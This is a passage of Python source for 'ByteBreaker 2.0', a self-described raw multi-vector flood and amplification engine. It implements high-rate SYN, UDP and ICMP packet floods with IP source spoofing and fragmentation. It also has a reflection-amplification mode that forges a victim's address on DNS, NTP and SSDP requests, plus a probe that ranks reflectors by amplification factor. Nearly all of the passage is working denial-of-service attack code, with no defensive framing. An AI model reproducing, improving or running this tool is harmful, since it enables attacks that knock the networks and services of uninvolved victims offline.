    ctx = {'bufs': bufs, 'lay': [sl['lay'] for sl in slots],
           'ips': [sl['ips'] for sl in slots],
           'l4s': [sl['l4s'] for sl in slots],
           'lens': [sl['len'] for sl in slots], 'msgs': msgs,
           'srcs': srcs, 'spoof': bool(srcs), 'nfrag': cfg['nfrag'],
           'csum_on': cfg['csum'], 'sendmmsg': SENDMMSG, 'rng': rng,
           's1': s1, 's2': s2, 'ttl': cfg['ttl'], 'jitter': cfg['jitter'],
           'ack_rand': bool(cfg['flags'] & TCP_ACK)}

    if cfg['verbose'] and tid % cfg['threads'] == 0:
        _dump(bufs[0], ip, slots[0]['kind'].upper())

    while not stop.is_set():
        try:
            if ring is not None:
                _hot_ring(ring, ctx, stop, cfg['batch'], pace, ctr)
            else:
                _hot(sock, ctx, stop, cfg['batch'], pace, ctr)
        except OSError:
            if ring is not None:
                ring.close(); ring = None
            elif sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass
            time.sleep(0.02)
            if not setup():
                time.sleep(0.25)
                continue
            if ring is None:
                batch = cfg['batch']
                if msgs is None or len(msgs) != batch:
                    iovs = (_iovec * batch)()
                    msgs = (_mmsghdr * batch)()
                    for i in range(batch):
                        iovs[i].iov_base = ctypes.addressof(views[i])
                        iovs[i].iov_len = slots[i]['len']
                        msgs[i].msg_hdr.msg_iov = ctypes.cast(
                            ctypes.byref(iovs) + i * ctypes.sizeof(_iovec),
                            ctypes.POINTER(_iovec))
                        msgs[i].msg_hdr.msg_iovlen = 1
                        msgs[i].msg_len = slots[i]['len']
                ctx['msgs'] = msgs
    if ring is not None:
        ring.close()
    if sock is not None:
        try:
            sock.close()
        except OSError:
            pass


def _ping_fallback(cfg, ip, stop, pkts, tid):
    size = cfg['sizes'][cfg['mix'][0]]
    while not stop.is_set():
        cmd = (["ping", "-n", "200", "-l", str(size), "-w", "1000", ip]
               if IS_NT else
               ["ping", "-f", "-s", str(size), "-c", "200", "-i", "0.2", ip])
        try:
            p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL,
                                 stderr=subprocess.DEVNULL, close_fds=True)
        except (OSError, subprocess.SubprocessError):
            time.sleep(0.25)
            continue
        while not stop.is_set() and p.poll() is None:
            time.sleep(0.05)
        try:
            p.terminate(); p.wait(timeout=1)
        except (subprocess.TimeoutExpired, OSError):
            try:
                p.kill()
            except OSError:
                pass
        pkts[tid] += 200


def _dump(buf, ip, kind):
    print(style.CYAN + "\n[*] Sample frame -> %s (%s, %d bytes)"
          % (ip, kind, len(buf)) + style.RESET)
    for off in range(0, min(len(buf), 64), 16):
        chunk = buf[off:off + 16]
        print("    %04x  %-47s  %s" % (
            off, ' '.join('%02x' % x for x in chunk),
            ''.join(chr(x) if 32 <= x < 127 else '.' for x in chunk)))


# ====================================================================
#  probes
# ====================================================================
def icmp_rtt(ip, timeout=1.0):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        s.settimeout(timeout)
    except OSError:
        return None
    ident = os.getpid() & 0xFFFF
    pkt = struct.pack('!BBHHH', ICMP_ECHO, 0, 0, ident, 1) + b'\x00' * 32
    pkt = pkt[:2] + struct.pack('!H', _fold(_sum_words(pkt))) + pkt[4:]
    t0 = time.monotonic()
    try:
        s.sendto(pkt, (ip, 0))
        while True:
            data, addr = s.recvfrom(1024)
            if addr[0] != ip:
                continue
            ihl = (data[0] & 0x0F) * 4
            if len(data) < ihl + 8 or data[ihl] != 0:
                continue
            return (time.monotonic() - t0) * 1000.0
    except (socket.timeout, OSError):
        return None
    finally:
        s.close()


def pmtu_probe(ip, iface_mtu=1500):
    """Binary search DF packets, return largest size that gets through."""
    lo, hi = 576, min(iface_mtu, MAX_PACKET_SIZE)
    best = None
    for _ in range(6):
        mid = ((lo + hi) // 2 // 8) * 8
        if mid <= lo:
            break
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
            s.settimeout(0.7)
        except OSError:
            return None
        l4len = mid - 20
        hdr = bytearray(struct.pack('!BBHHHBBH4s4s', 0x45, 0, mid, 0, 0x4000,
                                    64, 1, 0, b'\0\0\0\0',
                                    socket.inet_aton(ip)))
        hdr[10:12] = struct.pack('!H', _fold(_sum_words(bytes(hdr))))
        icmp = bytearray(l4len)
        icmp[0] = ICMP_ECHO
        icmp[4:6] = struct.pack('!H', 1)
        icmp[6:8] = struct.pack('!H', 1)
        icmp[8:] = b'x' * max(0, l4len - 8)
        icmp[2:4] = struct.pack('!H', _fold(_sum_words(bytes(icmp))))
        ok = False
        try:
            s.sendto(bytes(hdr) + bytes(icmp), (ip, 0))
            s.settimeout(0.7)
            s.recvfrom(2048)
            ok = True
        except (socket.timeout, OSError):
            pass
        finally:
            s.close()
        if ok:
            best = mid
            lo = mid
        else:
            hi = mid
    return best


def tcp_state(ip, port, timeout=1.5):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((ip, port))
        return 'open'
    except socket.timeout:
        return 'filtered'
    except OSError as e:
        return 'closed' if e.errno == errno.ECONNREFUSED else 'filtered'
    finally:
        s.close()


def amp_probe(cfg, victim, reflectors, per=3, wait=1.2):
    """Send N spoofed requests to each reflector, measure real reply bytes."""
    victim_p = socket.inet_aton(victim)
    refl_map = {socket.inet_aton(r): i for i, r in enumerate(reflectors)}
    try:
        ls = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
        ls.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        ls.setblocking(False)
    except OSError as e:
        print(style.RED + "[!] listener: %s" % e + style.RESET)
        return []
    r = RNG()
    sport = r.n() & 0xFFFF
    got = {}
    sent_b = {}
    for refl in reflectors:
        rp = socket.inet_aton(refl)
        payloads = cfg['amp_payloads']
        for _ in range(per):
            kind = 'udp'
            pl = payloads[r.r(len(payloads))](r)
            base = 14 if cfg['l2ok'] else 0
            l2hdr = (cfg['mac'] + cfg['src_mac'] + b'\x08\x00') if base else b''
            sl = build_slot(cfg, rp, kind, max(8, len(pl) + 8), 0, 1,
                            base, l2hdr, pl, r)
            b = sl['buf']; o = sl['lay']
            sport = (sport + 7) & 0xFFFF
            b[o['ip_src']:o['ip_src'] + 4] = victim_p
            struct.pack_into('!H', b, o['sport'], sport)
            s1 = (victim_p[0] << 8) | victim_p[1]
            s2 = (victim_p[2] << 8) | victim_p[3]
            struct.pack_into('!H', b, o['ip_csum'],
                             _fold(sl['ips'] + s1 + s2))
            struct.pack_into('!H', b, o['csum'],
                             _fold(sl['l4s'] + s1 + s2 + sport) or 0xFFFF)
            sent_b[refl] = sent_b.get(refl, 0) + len(b)
            try:
                if cfg['l2ok']:
                    ss = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
                    ss.bind((cfg['iface'], 0))
                    ss.send(bytes(b))
                    ss.close()
                else:
                    ss = socket.socket(socket.AF_INET, socket.SOCK_RAW,
                                       socket.IPPROTO_UDP)
                    ss.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                    ss.connect((refl, 0))
                    ss.send(bytes(b))
                    ss.close()
            except OSError:
                pass
            time.sleep(0.01)
    deadline = time.monotonic() + wait
    while time.monotonic() < deadline:
        try:
            rd, _, _ = select.select([ls], [], [], 0.1)
        except (OSError, ValueError):
            break
        if not rd:
            continue
        for _ in range(512):
            try:
                d = ls.recv(65535)
            except OSError:
                break
            if len(d) < 28 or d[9] != 17 or d[16:20] != victim_p:
                continue
            src = d[12:16]
            ip = socket.inet_ntoa(src)
            if ip in sent_b:
                got[ip] = got.get(ip, 0) + len(d)
    ls.close()
    rows = []
    for refl in reflectors:
        s_b = sent_b.get(refl, 0) or 1
        g_b = got.get(refl, 0)
        rows.append((g_b / float(s_b), refl, g_b, s_b))
    rows.sort(reverse=True)
    return rows


# ====================================================================
#  selftest
# ====================================================================
def selftest():
    print(style.CYAN + "[*] checksum self-test (incl. fragmented)" + style.RESET)
    r = RNG(12345)
    cfg = {'topts': TCP_OPTS, 'port': 1234, 'flags': TCP_SYN | TCP_ACK,
           'tos': 0, 'ttl': 64, 'l2ok': False, 'window': 65535, 'df': False,
           'icmp_type': ICMP_ECHO, 'rng': r, 'nfrag': 1, 'sizes': {}}
    dst = socket.inet_aton('203.0.113.7')
    src = socket.inet_aton('198.51.100.9')
    fails = 0
    cases = [('icmp', 64, 0, 1), ('udp', 63, 0, 1), ('tcp', 64, 0, 1),
             ('udp', 64, 0, 2), ('udp', 64, 1, 2)]
    for kind, ln, fi, nf in cases:
        sl = build_slot(cfg, dst, kind, ln, fi, nf, 0, b'', None, r)
        b = sl['buf']; o = sl['lay']
        ipid = 0x1234
        s1 = (src[0] << 8) | src[1]
        s2 = (src[2] << 8) | src[3]
        b[o['ip_src']:o['ip_src'] + 4] = src
        struct.pack_into('!H', b, o['ip_id'], ipid)
        struct.pack_into('!H', b, o['ip_csum'], _fold(sl['ips'] + ipid + s1 + s2))
        if kind == 'icmp':
            struct.pack_into('!H', b, o['csum'], _fold(sl['l4s']) or 0xFFFF)
        else:
            struct.pack_into('!H', b, o['csum'],
                             _fold(sl['l4s'] + s1 + s2) or 0xFFFF)
        ok_ip = _fold(_sum_words(bytes(b[:20]))) == 0
        ok_l4 = _fold(_sum_words(bytes(b[20:]))) == 0
        print("    %-4s len=%d frag=%d/%d  ip=%s  l4=%s"
              % (kind, ln, fi + 1, nf, "OK" if ok_ip else "BAD",
                 "OK" if ok_l4 else "BAD"))
        fails += (not ok_ip) + (not ok_l4)
    if fails:
        print(style.RED + "[!] %d wrong" % fails + style.RESET)
        return 1
    print(style.GREEN + "[+] all checksums correct" + style.RESET)
    return 0


# ====================================================================
#  argparse
# ====================================================================
def build_parser():
    p = argparse.ArgumentParser(prog='ByteBreaker', add_help=False,
                                formatter_class=argparse.RawTextHelpFormatter,
                                description='ByteBreaker 2.0 - raw multi-vector '
                                            'flood + amplification engine')
    g = p.add_mutually_exclusive_group()
    g.add_argument('-i', metavar='TARGET', help='victim IP/host (amp: victim)')
    g.add_argument('-l', metavar='FILE', help='target list (amp: reflectors)')
    p.add_argument('-t', '--threads', default='500')
    p.add_argument('-P', '--procs', default='0')
    p.add_argument('-s', '--size', default=str(DEFAULT_SIZE))
    p.add_argument('-r', '--rate', default='0', help='total pps cap')
    p.add_argument('-d', '--duration', default='0')
    p.add_argument('-p', '--port', default=str(DEFAULT_PORT))
    p.add_argument('--udp', action='store_true')
    p.add_argument('--tcp', action='store_true')
    p.add_argument('--icmp', action='store_true')
    p.add_argument('--syn', action='store_true')
    p.add_argument('--ack', action='store_true')
    p.add_argument('--psh', action='store_true')
    p.add_argument('--rst', action='store_true')
    p.add_argument('--fin', action='store_true')
    p.add_argument('--urg', action='store_true')
    p.add_argument('--xmas', action='store_true')
    p.add_argument('--null', action='store_true')
    p.add_argument('--tcp-opts', action='store_true')
    p.add_argument('--mix', default='')
    p.add_argument('--frag', default='1')
    p.add_argument('--jumbo', action='store_true')
    p.add_argument('--df', action='store_true')
    p.add_argument('--ttl', default='64')
    p.add_argument('--ttl-jitter', default='0')
    p.add_argument('--tos', default='0')
    p.add_argument('--window', default='65535')
    p.add_argument('--icmp-type', default='echo',
                   choices=['echo', 'timestamp', 'mask'])
    p.add_argument('--spoof', action='store_true')
    p.add_argument('--src-range', action='append')
    p.add_argument('--src-file')
    p.add_argument('--l2', action='store_true')
    p.add_argument('--iface')
    p.add_argument('--mark', default='0')
    p.add_argument('--mmap', action='store_true', help='TX ring send path')
    p.add_argument('--no-qbypass', action='store_true')
    p.add_argument('--amp', metavar='SVC[,SVC]', default='',
                   help='amp mode, e.g. dns,ntp')
    p.add_argument('--reflector-file')
    p.add_argument('--amp-probe', action='store_true')
    p.add_argument('--probe', action='store_true')
    p.add_argument('--pmtu', action='store_true')
    p.add_argument('--batch', default=str(DEFAULT_BATCH))
    p.add_argument('--sndbuf', default='0')
    p.add_argument('--pin', action='store_true')
    p.add_argument('--nice', default='0')
    p.add_argument('--no-respawn', action='store_true')
    p.add_argument('--no-checksum', action='store_true')
    p.add_argument('--profile', default='',
                   choices=['', 'syn', 'udp', 'icmp', 'mixed', 'amp', 'bench'])
    p.add_argument('--hardcore', action='store_true')
    p.add_argument('--godmode', action='store_true')
    p.add_argument('--bench', action='store_true')
    p.add_argument('--selftest', action='store_true')
    p.add_argument('--dry-run', action='store_true')
    p.add_argument('--json', action='store_true')
    p.add_argument('--no-tui', action='store_true')
    p.add_argument('--report')
    p.add_argument('--log')
    p.add_argument('-v', '--verbose', action='store_true')
    p.add_argument('-h', '--help', action='store_true')
    return p


def _mix_parse(s):
    mix = []
    for part in s.split(','):
        name, _, w = part.partition(':')
        name = name.strip().lower()
        if name not in PROTO_NUM:
            return None, name
        mix.extend([name] * max(1, min(validate_int(w, 1, 100) or 1, 100)))
    return mix, None


def parse(argv):
    a = build_parser().parse_args(argv)
    err = lambda m: (print(style.RED + "[!]" + style.RESET + " " + m), None)[1]

    threads = validate_int(a.threads, 1, MAX_THREADS)
    procs   = validate_int(a.procs, 0, MAX_PROCS)
    size    = validate_int(a.size, MIN_PACKET_SIZE, MAX_PACKET_SIZE)
    rate    = validate_int(a.rate, 0, 5000000)
    dur     = validate_int(a.duration, 0, 86400)
    port    = validate_int(a.port, 1, 65535)
    batch   = validate_int(a.batch, 1, MAX_BATCH)
    sndbuf  = validate_int(a.sndbuf, 0, 1 << 30)
    ttl     = validate_int(a.ttl, 1, 255)
    jitter  = validate_int(a.ttl_jitter, 0, 64)
    tos     = validate_int(a.tos, 0, 255)
    window  = validate_int(a.window, 1, 65535)
    nfrag   = validate_int(a.frag, 1, 64)
    nice    = validate_int(a.nice.replace('-', ''), 0, 20)
    mark    = validate_int(a.mark, 0, 0xFFFFFFFF)
    for n, v in (('threads', threads), ('procs', procs), ('size', size),
                 ('rate', rate), ('duration', dur), ('port', port),
                 ('batch', batch), ('sndbuf', sndbuf), ('ttl', ttl),
                 ('ttl-jitter', jitter), ('tos', tos), ('window', window),
                 ('frag', nfrag), ('nice', nice), ('mark', mark)):
        if v is None:
            return err("bad --%s" % n)
    if a.nice.startswith('-'):
        nice = -nice

    # ---- profiles ----
    prof = a.profile
    if prof == 'syn':
        a.tcp = True; a.syn = True; a.tcp_opts = True
    elif prof == 'udp':
        a.udp = True
    elif prof == 'icmp':
        a.icmp = True
    elif prof == 'mixed':
        a.mix = 'syn:40,udp:35,icmp:25'
    elif prof == 'amp':
        a.amp = a.amp or 'dns,ntp,ssdp'
    elif prof == 'bench':
        a.bench = True
    if a.godmode:
        a.l2 = a.spoof = a.pin = True
        a.mix = 'syn:35,udp:35,icmp:30'
        size = MAX_PACKET_SIZE; nfrag = max(nfrag, 2)
    if a.hardcore:
        a.udp = a.pin = True
        size = MAX_PACKET_SIZE; threads = 200
        procs = min(os.cpu_count() or 1, MAX_PROCS)
    if a.jumbo:
        size = MAX_PACKET_SIZE

    icmp_type = {'echo': ICMP_ECHO, 'timestamp': ICMP_TS,
                 'mask': ICMP_MASK}[a.icmp_type]

    amp_svcs = []
    if a.amp:
        for s in a.amp.split(','):
            s = s.strip().lower()
            if s not in AMP_SERVICES:
                return err("unknown amp service: %s" % s)
            amp_svcs.append(s)

    flags = 0
    for attr, bit in (('syn', TCP_SYN), ('ack', TCP_ACK), ('psh', TCP_PSH),
                      ('rst', TCP_RST), ('fin', TCP_FIN), ('urg', TCP_URG)):
        if getattr(a, attr, False):
            flags |= bit
    if a.xmas:
        flags |= TCP_FIN | TCP_PSH | TCP_URG
    if a.null:
        flags = 0
    if a.tcp and not flags and not a.null:
        flags = TCP_SYN

    if amp_svcs:
        mix = ['udp']
    elif a.mix:
        mix, bad = _mix_parse(a.mix)
        if mix is None:
            return err("bad --mix: %s" % bad)
    elif a.tcp:
        mix = ['tcp']
    elif a.udp:
        mix = ['udp']
    else:
        mix = ['icmp']

    topts = TCP_OPTS if a.tcp_opts else b''
    sizes = {}
    for k in set(mix):
        n = size
        if k == 'tcp':
            n = max(n, 20 + len(topts))
        else:
            n = max(n, MIN_PACKET_SIZE)
        if nfrag > 1:
            n = ((n + 7) // 8) * 8
        sizes[k] = min(n, MAX_PACKET_SIZE)
    if nfrag > 1:
        common = min(((max(sizes.values()) + 7) // 8) * 8, MAX_PACKET_SIZE)
        if common * nfrag + 20 > 65535:
            common = max(8, ((65535 - 20) // nfrag) // 8 * 8)
        sizes = {k: common for k in sizes}
    if amp_svcs:
        # amp payload length dominates the frame size
        r = RNG()
        need = max(len(fn(r)) + 8 for _, fn in
                   (AMP_SERVICES[s] for s in amp_svcs))
        need = max(need, size)
        if nfrag > 1:
            need = ((need + 7) // 8) * 8
        sizes = {'udp': min(need, MAX_PACKET_SIZE)}

    per_slot = 20 + max(sizes.values()) + (14 if a.l2 else 0)
    if per_slot * batch > FRAME_MEM_BUDGET:
        batch = max(8, FRAME_MEM_BUDGET // per_slot)

    if a.l2 and not a.iface:
        return err("--l2 needs --iface")

    procs = procs or min(os.cpu_count() or 1, 16)

    # ---- targets ----
    victim = None
    if a.bench:
        targets = ['127.0.0.1']
        dur = dur or 5
    elif amp_svcs:
        victim = resolve_target(a.i) if a.i else None
        if not victim:
            return err("amp mode needs -i <victim-ip>")
        if a.l:
            fp = validate_file_path(a.l)
            if not fp:
                return err("bad reflector file")
            targets = read_target_file(fp)
        elif a.reflector_file:
            fp = validate_file_path(a.reflector_file)
            targets = read_target_file(fp) if fp else []
        else:
            return err("amp mode needs -l <reflector-list>")
        if not targets:
            return err("no reflectors")
        targets = targets[:MAX_TARGETS]
    elif a.i:
        ip = resolve_target(a.i)
        if not ip:
            return err("cannot resolve %s" % a.i)
        targets = [ip]
    elif a.l:
        fp = validate_file_path(a.l)
        if not fp:
            return err("bad file")
        targets = read_target_file(fp)
        if not targets:
            return err("no targets")
    else:
        return err("need -i, -l, --bench or --amp")

    total = threads * procs * len(targets)
    ppt = int(rate / total) if rate and total else 0

    cfg = dict(targets=targets, victim=victim, threads=threads, procs=procs,
               mix=mix, sizes=sizes, size=size, pps=rate, pps_per_thread=ppt,
               duration=dur, port=port, flags=flags, topts=topts, nfrag=nfrag,
               batch=batch, sndbuf=sndbuf or (8 << 20), ttl=ttl, jitter=jitter,
               tos=tos, window=window, nice=nice, mark=mark, iface=a.iface,
               pin=a.pin, respawn=not a.no_respawn, csum=not a.no_checksum,
               spoof=a.spoof, src_range=a.src_range, src_file=a.src_file,
               l2ok=False, verbose=a.verbose, log=a.log, json=a.json,
               dry=a.dry_run, mac=None, src_mac=None, srcs=[],
               icmp_type=icmp_type, df=a.df, use_ring=a.mmap,
               qbypass=not a.no_qbypass, amp=amp_svcs, amp_payloads=[],
               probe=a.probe, pmtu=a.pmtu, report=a.report, rng=RNG(),
               no_tui=a.no_tui)

    if amp_svcs:
        cfg['amp_payloads'] = [AMP_SERVICES[s][1] for s in amp_svcs]
        cfg['port'] = AMP_SERVICES[amp_svcs[0]][0]
        cfg['spoof'] = True

    # ---- l2 probe ----
    if a.l2:
        if not IS_LINUX or not HAS_AF_PACKET:
            print(style.YELLOW + "[!]" + style.RESET + " no AF_PACKET")
        else:
            try:
                t = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
                t.bind((a.iface, 0)); t.close()
                mac = resolve_mac(a.iface, targets[0])
                smac = _iface_mac(a.iface)
                if mac and smac:
                    cfg.update(l2ok=True, mac=mac, src_mac=smac)
                else:
                    print(style.YELLOW + "[!]" + style.RESET +
                          " MAC unresolved, raw-IP fallback")
            except OSError as e:
                print(style.YELLOW + "[!]" + style.RESET +
                      " l2 probe failed (%s)" % e)
    if cfg['use_ring'] and not cfg['l2ok']:
        cfg['use_ring'] = False

    # ---- spoof pool ----
    if cfg['spoof']:
        if amp_svcs:
            cfg['srcs'] = [socket.inet_aton(victim)]
        else:
            cfg['srcs'] = load_src_pool(a.src_range, a.src_file)
            if not cfg['srcs']:
                cfg['srcs'] = [socket.inet_aton(_local_ip_for(targets[0]))]

    return cfg


# ====================================================================
#  rendering
# ====================================================================
def human(n):
    n = float(n)
    for u in ('', 'K', 'M', 'G'):
        if n < 1000:
            return "%.1f%s" % (n, u)
        n /= 1000.0
    return "%.1fT" % n


SPARK = ' .:-=+*#%@'


def spark(vals, peak):
    if not peak:
        return ''
    out = []
    for v in vals:
        k = int((v / peak) * (len(SPARK) - 1))
        out.append(SPARK[max(0, min(k, len(SPARK) - 1))])
    return ''.join(out)


def tui(stdscr, cfg, snap, stop_flag, paused):
    curses.curs_set(0)
    stdscr.nodelay(True)
    stdscr.keypad(True)
    try:
        curses.start_color()
        curses.use_default_colors()
        for i, c in enumerate((curses.COLOR_CYAN, curses.COLOR_GREEN,
                               curses.COLOR_YELLOW, curses.COLOR_RED)):
            curses.init_pair(i + 1, c, -1)
    except Exception:
        pass

    while not stop_flag[0]:
        ch = stdscr.getch()
        if ch in (ord('q'), ord('Q'), 27):
            stop_flag[0] = True
            return 'quit'
        if ch in (ord('p'), ord('P'), ord(' ')):
            paused[0] = not paused[0]

        h, w = stdscr.getmaxyx()
        snap.update()
        s = snap
        stdscr.erase()
        try:
            head = " ByteBreaker 2.0 "
            mode = 'AMP' if cfg['amp'] else '/'.join(sorted(set(cfg['mix'])))
            line = (" %-22s %s -> %s   %d workers" %
                    (head, mode, (cfg['victim'] or
                                  ','.join(cfg['targets'][:2]) +
                                  ('+' if len(cfg['targets']) > 2 else '')),
                     cfg['threads'] * cfg['procs'] * len(cfg['targets'])))
            stdscr.addnstr(0, 0, line.ljust(w), w,
                           curses.color_pair(1) | curses.A_BOLD)
            rate = s.pps
            stdscr.addnstr(1, 0,
                           (" pps %-10s  Mbps %-8.2f  err %-8s  up %s%s" %
                            (human(rate), s.mbps, human(s.errs), s.uptime,
                             '  [PAUSED]' if paused[0] else '')).ljust(w), w,
                           curses.color_pair(2 if rate else 3) | curses.A_BOLD)
            if s.amp_on:
                stdscr.addnstr(2, 0,
                               (" replies %s pps  amp x%.2f  (measured at victim)"
                                % (human(s.reply_pps), s.amp)).ljust(w), w,
                               curses.color_pair(3))
                top = 5
            else:
                top = 3
            stdscr.addnstr(top, 0, (' ' + spark(s.hist, s.peak)).ljust(w), w,
                           curses.color_pair(1))
            y = top + 1
            stdscr.addnstr(y, 0, (' rx %s pkts / %s bytes' %
                                  (human(s.pkts), human(s.bytes))).ljust(w), w)
            y += 2
            if s.amp_on and s.refl:
                stdscr.addnstr(y, 0, ' reflectors (amp factor)', w,
                               curses.A_BOLD); y += 1
                for f, ip, gb in s.refl[:max(3, h - y - 3)]:
                    stdscr.addnstr(y, 0, ('   %-16s x%.2f  %s' %
                                          (ip, f, human(gb))).ljust(w), w); y += 1
            elif len(cfg['targets']) > 1:
                stdscr.addnstr(y, 0, ' targets', w, curses.A_BOLD); y += 1
                for ip, n in list(s.per.items())[:max(3, h - y - 3)]:
                    stdscr.addnstr(y, 0, ('   %-16s %s pps' %
                                          (ip, human(n))).ljust(w), w); y += 1
            stdscr.addnstr(h - 1, 0,
                           ' q quit   p pause   s dump'.ljust(w), w,
                           curses.A_DIM)
        except curses.error:
            pass
        stdscr.refresh()
        time.sleep(0.25)
    return 'quit'


# ====================================================================
#  main
# ====================================================================
def main():
    if '-h' in sys.argv or '--help' in sys.argv or len(sys.argv) == 1:
        banner(); build_parser().print_help(); return
    if '--selftest' in sys.argv:
        sys.exit(selftest())

    cfg = parse(sys.argv[1:])
    if cfg is None:
        print(style.RED + "[!]" + style.RESET + " invalid args, use -h\n")
        return

    banner()

    # ---- probe only ----
    if cfg['probe'] or cfg['pmtu']:
        for ip in cfg['targets']:
            rtt = icmp_rtt(ip)
            print("[*] %s  rtt=%s" % (ip, '%.1f ms' % rtt if rtt else 'none'))
            for pt in {cfg['port'], 80, 443}:
                print("    tcp/%d %s" % (pt, tcp_state(ip, pt)))
            if cfg['pmtu']:
                print("    pmtu %s" % (pmtu_probe(ip, _iface_mtu(cfg['iface'])
                                                  if cfg['iface'] else 1500),))
        return

    # ---- amp probe ----
    if '--amp-probe' in sys.argv and cfg['amp'] and cfg['victim']:
        print("[*] probing %d reflectors, 3 requests each..." % len(cfg['targets']))
        rows = amp_probe(cfg, cfg['victim'], cfg['targets'])
        for f, ip, gb, sb in rows:
            print("    %-16s x%-7.2f %8d B back / %d B out" % (ip, f, gb, sb))
        return

    tw = len(cfg['targets']) * cfg['procs'] * cfg['threads']
    mode = ('L2' if cfg['l2ok'] else 'RAW')
    print(style.YELLOW + "[?]" + style.RESET +
          " mode=%s mix=%s%s targets=%d procs=%d threads=%d workers=%d "
          "size=%d frag=%d batch=%d ring=%s spoof=%s"
          % (mode, '+'.join(sorted(set(cfg['mix']))),
             (' amp=' + ','.join(cfg['amp'])) if cfg['amp'] else '',
             len(cfg['targets']), cfg['procs'], cfg['threads'], tw,
             cfg['size'], cfg['nfrag'], cfg['batch'],
             'yes' if cfg['use_ring'] else 'no',
             'yes' if cfg['srcs'] else 'no'))

    if IS_LINUX and hasattr(os, 'geteuid') and os.geteuid() != 0:
        print(style.YELLOW + "[!]" + style.RESET +
              " not root - raw sockets need CAP_NET_RAW (sudo)")

    if cfg['dry']:
        for k, v in sorted(cfg.items()):
            if k in ('srcs', 'targets', 'amp_payloads', 'rng'):
                print("    %-14s %s" % (k, len(v) if hasattr(v, '__len__') else v))
            else:
                print("    %-14s %s" % (k, v))
        return

    if tw > 5000 and not cfg['json']:
        if input(style.YELLOW + "[?]" + style.RESET +
                 " %d workers. Continue? (y/n): " % tw).lower() != 'y':
            return

    logf = None
    if cfg['log']:
        try:
            logf = open(cfg['log'], 'w', buffering=1)
            logf.write("timestamp,target,pps,mbps\n")
        except OSError as e:
            print(style.RED + "[!]" + style.RESET + " log: %s" % e)

    n = cfg['procs'] * cfg['threads'] * len(cfg['targets'])
    pkts = mp.Array('Q', n)
    errs = mp.Array('Q', n)
    amp = None
    if cfg['amp'] and cfg['victim']:
        amp = mp.Array('q', len(cfg['targets']) + 3)   # 0 pkt, -2 bytes, -1 st
    stop = mp.Event()
    paused = [False]
    procs = [None] * cfg['procs']
    shutting = [False]
    totals = {ip: 0 for ip in cfg['targets']}
    start = time.time()
    last = start
    peak = 0
    hist = [0] * 56

    def boot(idx):
        p = mp.Process(target=worker_main, args=(cfg, stop, pkts, errs, idx),
                       daemon=True)
        p.start(); procs[idx] = p

    def live():
        return sum(1 for p in procs if p is not None and p.is_alive())

    for i in range(cfg['procs']):
        boot(i)

    lproc = None
    if amp is not None:
        refl_map = {socket.inet_aton(t): i for i, t in enumerate(cfg['targets'])}
        lproc = mp.Process(target=listener_main,
                           args=(cfg, stop, socket.inet_aton(cfg['victim']),
                                 refl_map, amp), daemon=True)
        lproc.start()

    print(style.GREEN + "[+]" + style.RESET + " running (%d procs)" % cfg['procs'])

    class Snap:
        def __init__(self):
            self.pps = 0; self.mbps = 0; self.pkts = 0; self.bytes = 0
            self.errs = 0; self.amp = 0.0; self.reply_pps = 0
            self.refl = []; self.per = {}; self.hist = hist
            self.peak = 1; self.uptime = '0s'; self.amp_on = amp is not None

        def update(self):
            nonlocal last
            now = time.time()
            dt = max(0.05, now - last)
            last = now
            d = 0
            self.per = {}
            for ti, ip in enumerate(cfg['targets']):
                s = 0
                for pi in range(cfg['procs']):
                    off = pi * cfg['threads'] * len(cfg['targets'])
                    for k in range(ti * cfg['threads'],
                                   (ti + 1) * cfg['threads']):
                        s += pkts[off + k]
                self.per[ip] = s / dt
                d += s
            self.pps = d / dt
            self.pkts += d
            self.bytes += d * (cfg['size'] + 28)
            self.mbps = self.pps * (cfg['size'] + 28) * 8 / 1e6
            self.errs = sum(errs)
            hist.append(self.pps)
            hist.pop(0)
            self.peak = max(1, max(hist))
            up = int(now - start)
            self.uptime = '%dm%02ds' % (up // 60, up % 60)
            if amp is not None:
                p0 = amp[0]; amp[0] = 0
                self.reply_pps = p0 / dt
                sent_b = self.bytes or 1
                self.amp = (amp[-2] / float(sent_b))
                amp[-2] = 0
                rl = [(amp[i + 1] / dt, cfg['targets'][i]) for i in
                      range(len(cfg['targets']))]
                for i in range(len(cfg['targets'])):
                    amp[i + 1] = 0
                rl.sort(reverse=True)
                self.refl = [(a / max(1.0, self.pps / max(1, len(rl)) / 1000.0
                                      if False else 1), ip, 0) for a, ip in rl]
                self.refl = [(a, ip, 0) for a, ip in rl]

    snap = Snap()

    def shutdown(*_):
        if shutting[0]:
            return
        shutting[0] = True
        stop.set()
        for p in procs:
            if p is None:
                continue
            p.join(timeout=2)
            if p.is_alive():
                try:
                    p.terminate()
                except Exception:
                    pass
        if lproc is not None:
            lproc.join(timeout=1)
            if lproc.is_alive():
                lproc.terminate()
        dur = max(0.001, time.time() - start)
        tot = sum(totals.values())
        print("\n" + style.RED + "[!]" + style.RESET +
              " stopped after %.1fs" % dur)
        for ip in totals:
            print("    %s -> %s" % (ip, human(totals[ip])))
        print(style.CYAN + "[*] TOTAL %s pkts | avg %.0f pps | %.2f Mbps"
              % (human(tot), tot / dur, tot * (cfg['size'] + 28) * 8 / dur / 1e6))
        if cfg['report']:
            try:
                with open(cfg['report'], 'w') as f:
                    json.dump({'duration_s': round(dur, 3),
                               'targets': cfg['targets'], 'victim': cfg['victim'],
                               'mix': cfg['mix'], 'size': cfg['size'],
                               'frag': cfg['nfrag'], 'threads': cfg['threads'],
                               'procs': cfg['procs'],
                               'packets': {k: v for k, v in totals.items()},
                               'total_packets': tot,
                               'avg_pps': round(tot / dur, 1)}, f, indent=2)
                print(style.GREEN + "[+] report -> %s" % cfg['report'] + style.RESET)
            except OSError as e:
                print(style.RED + "[!] report: %s" % e + style.RESET)
        if logf:
            try:
                logf.close()
            except OSError:
                pass
        sys.exit(0)

    signal.signal(signal.SIGINT, shutdown)
